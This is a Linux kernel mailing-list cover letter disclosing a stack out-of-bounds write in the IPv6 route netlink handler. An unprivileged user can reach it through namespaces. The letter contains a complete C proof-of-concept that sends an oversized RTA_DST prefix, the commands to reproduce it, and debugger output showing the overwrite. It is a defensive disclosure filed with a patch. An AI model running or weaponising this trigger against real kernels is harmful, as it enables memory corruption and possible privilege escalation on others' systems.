Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=74.125.82.54
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1796960777;
	b=1PHU+A2EXm4D/fS5nFd1eWREI8tzYOOkSBNlJfAP6iC8ZEBT5UodbEgKZbCbLRiycPr7
	 LCeZ5Mx+cp4XNdiIUxG0PVi5mIZPEbG8E5DLy1tZI2rY0iEb54jLLo7Eb7p31QVLD8otK
	 E2cUkDae3ZXMVCvzbG/Q9KQX7ltdp9Jah7jv7OtA6Z6XOt2xu9cDNKMC0hEhSWfkuFOpV
	 C6UnhWBxRKLQOVmdlgEgtMBes2PwGJVNqONTBpYUYThNvGXFGPbEbEjLCRc8OeTcsybAF
	 1Pu84FHM7XOv7eIZ8WJd3BVV2UWk4sDN3LvxHNIDr9e0wltGwFFQ3FGqlVxQ52JoAUA==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1796960777;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Gm-Message-State:X-Gm-Gg:X-Received:Received:From:To:Cc:Subject:
	 Date:Message-ID:X-Mailer:MIME-Version:Content-Transfer-Encoding;
	bh=uEjo7sy33LnQ34IgC2r6M1wWxuhKpxljfPoYJcloqlQ=;
	b=E+UNHiO7ErvonwRL+6DNnlGLtjFC2hsRDcYPbDXHYI8WGlnCdwHR6LahM7o5LgGKUutu
	 hgDy6Y+Fxlx34puszJE+xEfR0wSQm8VW9Or6cM7sv76yaYuSk/Xdz5NTu+NpCjpPK0Jir
	 TYLLNKH2+Iuvn4cSD9EGPxQsyDGxByXADAqj4ZvauDhx6NrkP79v4aIQkN1iruGKrLtbc
	 5HUUld0p6g2EYo0lYN909i24EoxyjrURaBaF4GxvZ39RvpVFUeAJHPFgryVR5iqn1/7jU
	 RcuzrhtoP3B+QWMp64VJ+niPZ/F1r9EfiIbnGmgPeU77gWG7l01zScEB6HM9PwodPqg==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dmarc=pass header.from=nebusec.ai;
	spf=pass smtp.mailfrom=nebusec.ai;
	dkim=pass header.d=nebusec.ai header.i=@nebusec.ai header.a=rsa-sha256 header.s=google header.b=GnoQgvOm;
	arc=none smtp.remote-ip=74.125.82.54
Received: from mail-dl1-f54.google.com (mail-dl1-f54.google.com [74.125.82.54])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 76462606A31D
	for <netdev@vger.kernel.org>; Fri, 11 Dec 2026 03:46:17 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 76462606A31D
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=quarantine dis=none) header.from=nebusec.ai
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=nebusec.ai
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key, unprotected) header.d=nebusec.ai header.i=@nebusec.ai header.a=rsa-sha256 header.s=google header.b=GnoQgvOm
Received: by mail-dl1-f54.google.com with SMTP id a92af1059eb24-1a3c08d6928so313702c88.0
        for <netdev@vger.kernel.org>; Thu, 10 Dec 2026 19:46:17 -0800 (PST)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=nebusec.ai; s=google; t=1796960776; x=1797565576; darn=vger.kernel.org;
        h=content-transfer-encoding:mime-version:message-id:date:subject:cc
         :to:from:from:to:cc:subject:date:message-id:reply-to:content-type;
        bh=uEjo7sy33LnQ34IgC2r6M1wWxuhKpxljfPoYJcloqlQ=;
        b=GnoQgvOm90mLfSGSaqhFSCILK4maum9mdDzaICAqzzNGdYzuNjic/dw22ZibAy3G5h
         YNf9LGjfuYSqAHlS7yiTRMNKmHhlqVGo3+e9rg7aKiRIosrW5RcLr+PUlVwb+OYTfkqk
         94jOyCLqwBKdu1HvfX2fW+pZpKLk76bVZtM06Tk+qT5WWoY8kH42EsEs4Q91pmzES/pO
         kFQInIKJ94l/Er1erpNOcA5i8TvxrskV4eBQ5pWm1eNAp6KLQa54jCVRHvUgveW9rwqb
         +IyKxomVlqhsjSUQdfc4UaxjyuuNV3HctG+shnhoD+svTl4Ze0ZzLf0E8Lkmoq7NDgWR
         Pamg==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1796960776; x=1797565576;
        h=content-transfer-encoding:mime-version:message-id:date:subject:cc
         :to:from:x-gm-gg:x-gm-message-state:from:to:cc:subject:date
         :message-id:reply-to:content-type;
        bh=uEjo7sy33LnQ34IgC2r6M1wWxuhKpxljfPoYJcloqlQ=;
        b=QArrQfYZtKq1yajslFrlpJ+j7Lmj4BKg0pQ1Wi5WIi7uvkVQJndNxAULXcqM5gvrvY
         vFg2Ro7rqWARb2rfRlYuSmRJM7ZYipkBlBSNwCmq+9CwqY6T0R2ZHWWuOSvVdsNOwhPV
         TEXfbtB0weSNvZnPVW8yEYJebVdkm2d/5jK38yR5BNQfvgVgDWLnp2m+aOlUgHcog8NH
         9o3vBCUX9eyLlLG9HuKW7igRHRgpSEFiKfY5e5o4aycCWArBe29Apg9Q5JB9Y7tK+Rn0
         uDFsVlOhKGuh8ANzCAMf0u/cfLi762mmprSbCUTAXET2priQEiLcZE5/s1FHlxzPE4vQ
         Vfgg==
X-Gm-Message-State: APuU4Z90KZb2SaOC4nIRdPiqH9XrnLROGUxeNqWUbRhpMA8M8WsE/Qwu
	mrXYK/XKp7aV6N3u8zlE1Tk+NxTtVJ4EfVSvMlTsL2g/Mr1KcEI17FxMNIJjzTfgxJb2jsGuWzq
	rzeIutg==
X-Gm-Gg: AZFdTZeCuKAZchm62ykUHPaLsFuNKbDR8gByK6WjM+nZwD5ol7HS6//FzuXcNXrq1U6
	rjUlC0CmCgL6yMryy+CefrhoP4Dwm0ReBCM3GrPzAwPWZmoZ2VAhmRUnOFJfhTBR8KJ+iYBmD8G
	iFIXi662vGkTXmgIHIXj1ljjMYSDKbLwGY1exAvs2ubi0+Lxp3DYYgwEUqM9Jg/wgVM9Ptl4c0m
	IrGUTUQ+eCWV1O026orYBbdcQPzN7Si8WK5qRyjpRXRdF4CRdAv3z4zdZEzdkdMTMXS6R+WkO7M
	n0caTxg6p+5KH7TaAsNmOW6gDIanF4G7llyCZAXWLuyA4iMru480KOaJ0Rz1g2XTmhlw7K7fYaD
	funzMN4Q3FiWWppDxXxtH+bcVwwPv2wJjs2ggCTvFaOMTK1Cdjh1PFeE8O/EgA9fM8v/DV2WpFl
	3x3f4lYTi7ZkfE20TQv/itWtBuGjowj3n8dpAjPWD23DgGOlw8JduXTGY7clO0KW8GygxMzPZCd
	row63as0fnFbSlUrlNq+JxbP0R1eDLoekBA4llBpj9GGnS6nRdZg0Rj+tA/ZYjpTsG2LsWMoG+h
	pN6KBxmhWUlhj6wBxeV4aYLwEnkWdZKRB+WvzJw=
X-Received: by 2002:a05:7022:b182:10b0:1b5:5a81:d388 with SMTP id a92af1059eb24-1b614d5315emr1261227c88.4.1796960776087;
        Thu, 10 Dec 2026 19:46:16 -0800 (PST)
Received: from enjou-Legion-Y7000P-2019 ([174.136.206.51])
        by smtp.gmail.com with ESMTPSA id a92af1059eb24-1b618941205sm1302009c88.1.2026.12.10.19.46.12
        (version=TLS1_3 cipher=TLS_AES_256_GCM_SHA384 bits=256/256);
        Thu, 10 Dec 2026 19:46:15 -0800 (PST)
From: Ren Wei <weir@nebusec.ai>
To: netdev@vger.kernel.org
Cc: dsahern@kernel.org,
	idosch@nvidia.com,
	davem@davemloft.net,
	edumazet@kernel.org,
	kuba@kernel.org,
	pabeni@redhat.com,
	willemb@google.com,
	horms@kernel.org,
	vega@nebusec.ai,
	x24n8t@gmail.com,
	weir@nebusec.ai
Subject: [PATCH net 0/1] ipv6: fix stack out-of-bounds write in rtm_to_fib6_config()
Date: Fri, 11 Dec 2026 11:46:09 +0800
Message-ID: <cover.1796818005.git.x24n8t@gmail.com>
X-Mailer: git-send-email 2.53.0
X-Mailing-List: netdev@vger.kernel.org
List-Id: <netdev.vger.kernel.org>
List-Post: <mailto:netdev@vger.kernel.org>
List-Help: <mailto:netdev+help@vger.kernel.org>
List-Subscribe: <mailto:netdev+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:netdev+unsubscribe@vger.kernel.org>
List-Owner: <mailto:netdev+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
Content-Transfer-Encoding: 8bit

From: Zixuan Wang <x24n8t@gmail.com>

Hi Linux kernel maintainers,

We found and validated an issue in net/ipv6/route.c. The bug is
reachable by a non-root user via user and net namespace.

This bug is tracked at: https://bugtracker.nebusec.ai/f/10650

We will provide detailed information about the bug in this email, along
with a PoC to trigger it.

---- details below ----

Bug details:

rtm_to_fib6_config() computes plen as (rtm->rtm_dst_len + 7) >> 3 and
(rtm->rtm_src_len + 7) >> 3 before validating rtm_dst_len and
rtm_src_len. Because rtm_ipv6_policy does not cap RTA_DST or RTA_SRC, a
CAP_NET_ADMIN sender (including inside unshare -Urn) can set
rtm_dst_len or rtm_src_len > 128 and supply a 32-byte attribute,
causing nla_memcpy() into the 16-byte struct in6_addr fields
(cfg->fc_dst and cfg->fc_src) to write up to 32 bytes on the stack.

- RTA_DST with rtm_dst_len=255 (32 bytes) overflows fc_dst into fc_src.
- RTA_SRC with rtm_src_len=255 (32 bytes) overflows fc_src into
  fc_prefsrc regardless of whether CONFIG_IPV6_SUBTREES is enabled.
- inet6_rtm_delroute() does not call fib6_config_validate() at all, so
  RTM_DELROUTE reaches ip6_route_del() -> fib6_locate() with the
  oversized prefix length and corrupted cfg.

Reproducer:

gcc -O2 -static -o poc poc.c
unshare -Urn ./poc
unshare -Urn ./poc --del

We ran the PoC in a 4 vCPU, 4 GB RAM x86_64 QEMU environment.

------BEGIN poc.c------
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <linux/netlink.h>
#include <linux/rtnetlink.h>
#include <net/if.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#ifndef ARRAY_SIZE
#define ARRAY_SIZE(a) (sizeof(a) / sizeof((a)[0]))
#endif

static void die(const char *what)
{
	perror(what);
	exit(EXIT_FAILURE);
}

static void add_attr(void *buf, size_t *off, unsigned short type,
		       const void *data, unsigned short len)
{
	struct rtattr *rta = (struct rtattr *)((char *)buf + *off);
	size_t total = RTA_LENGTH(len);
	size_t aligned = RTA_ALIGN(total);

	if (*off + aligned > 128) {
		fprintf(stderr, "attribute buffer too small\n");
		exit(EXIT_FAILURE);
	}

	rta->rta_type = type;
	rta->rta_len = total;
	memcpy(RTA_DATA(rta), data, len);
	if (aligned > total)
		memset((char *)rta + total, 0, aligned - total);
	*off += aligned;
}

static int parse_errno(const struct nlmsghdr *nlh)
{
	const struct nlmsgerr *err = NLMSG_DATA(nlh);

	if (nlh->nlmsg_type != NLMSG_ERROR || nlh->nlmsg_len < NLMSG_LENGTH(sizeof(*err))) {
		fprintf(stderr, "unexpected netlink reply type=%u len=%u\n",
			nlh->nlmsg_type, nlh->nlmsg_len);
		return -1;
	}

	return err->error;
}

int main(int argc, char **argv)
{
	struct {
		struct nlmsghdr nlh;
		struct rtmsg rtm;
		char attrbuf[128];
	} req;
	struct {
		struct nlmsghdr nlh;
		struct nlmsgerr err;
		char extra[256];
	} resp;
	uint8_t dst[32];
	size_t attr_off = 0;
	int fd;
	int ret;
	unsigned short msg_type = RTM_NEWROUTE;
	unsigned short nl_flags = NLM_F_REQUEST | NLM_F_ACK | NLM_F_CREATE | NLM_F_EXCL;

	if (argc > 1 && strcmp(argv[1], "--del") == 0) {
		msg_type = RTM_DELROUTE;
		nl_flags = NLM_F_REQUEST | NLM_F_ACK;
	}

	for (size_t i = 0; i < ARRAY_SIZE(dst); i++)
		dst[i] = (uint8_t)i;

	memset(&req, 0, sizeof(req));
	req.nlh.nlmsg_type = msg_type;
	req.nlh.nlmsg_flags = nl_flags;
	req.nlh.nlmsg_len = NLMSG_LENGTH(sizeof(req.rtm));
	req.rtm.rtm_family = AF_INET6;
	req.rtm.rtm_dst_len = 255;
	req.rtm.rtm_table = RT_TABLE_MAIN;
	req.rtm.rtm_type = RTN_UNICAST;

	add_attr(req.attrbuf, &attr_off, RTA_DST, dst, sizeof(dst));
	add_attr(req.attrbuf, &attr_off, RTA_TABLE, &(uint32_t){ RT_TABLE_MAIN }, sizeof(uint32_t));
	req.nlh.nlmsg_len += attr_off;

	fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_ROUTE);
	if (fd < 0)
		die("socket(AF_NETLINK)");

	if (send(fd, &req, req.nlh.nlmsg_len, 0) < 0)
		die("send(netlink)");

	memset(&resp, 0, sizeof(resp));
	ret = recv(fd, &resp, sizeof(resp), 0);
	if (ret < 0)
		die("recv(netlink)");

	ret = parse_errno(&resp.nlh);
	printf("netlink errno=%d (%s)\n", ret, ret == 0 ? "OK" : strerror(-ret));
	close(fd);
	return ret == 0 ? EXIT_SUCCESS : EXIT_FAILURE;
}
------END poc.c--------

----BEGIN crash log----
Note: KASAN and FORTIFY_SOURCE do not emit a splat here because
nla_memcpy() takes a void * destination and KASAN does not insert
redzones between adjacent struct in6_addr fields inside struct
fib6_config on the stack. The overwrite was observed directly via
bpftrace and QEMU GDB stub right after rtm_to_fib6_config() returns:

root@syzkaller:~# ./poc.sh
netlink errno=-22 (Invalid argument)
Attaching 2 probes...
retval=0 dst_len=255 src_len=0 src=10 11 12 13 14 15 16 17 prefsrc=00 00 00 00

root@syzkaller:~# install -m755 /root/poc /home/test_user/poc
root@syzkaller:~# chown test_user:test_user /home/test_user/poc
root@syzkaller:~# SENDER_CMD='su - test_user -c "unshare -Urn /home/test_user/poc"' ./poc.sh
netlink errno=-22 (Invalid argument)
Attaching 2 probes...
retval=0 dst_len=255 src_len=0 src=10 11 12 13 14 15 16 17 prefsrc=00 00 00 00

test_user@syzkaller:~$ /home/test_user/poc
netlink errno=-1 (Operation not permitted)

QEMU GDB capture on net.git (d6606682f79e) at rtm_to_fib6_config() return:
Thread 3 hit Breakpoint 1, 0xffffffff85ed74e7 in inet6_rtm_newroute ()
CAPTURE1 retval=0 fc_dst_len=255 fc_src_len=0
--- fc_dst (+0x24) ---
0xffffc900012777d4:	0x00	0x01	0x02	0x03	0x04	0x05	0x06	0x07
0xffffc900012777dc:	0x08	0x09	0x0a	0x0b	0x0c	0x0d	0x0e	0x0f
--- fc_src (+0x34) ---
0xffffc900012777e4:	0x10	0x11	0x12	0x13	0x14	0x15	0x16	0x17
0xffffc900012777ec:	0x18	0x19	0x1a	0x1b	0x1c	0x1d	0x1e	0x1f
--- fc_prefsrc (+0x44) ---
0xffffc900012777f4:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
0xffffc900012777fc:	0x00	0x00	0x00	0x00	0x00	0x00	0x00	0x00
----END crash log----

Zixuan Wang (1):
  ipv6: validate prefix lengths in rtm_to_fib6_config()

 net/ipv6/route.c | 10 ++++++++++
 1 file changed, 10 insertions(+)

-- 
2.56.1

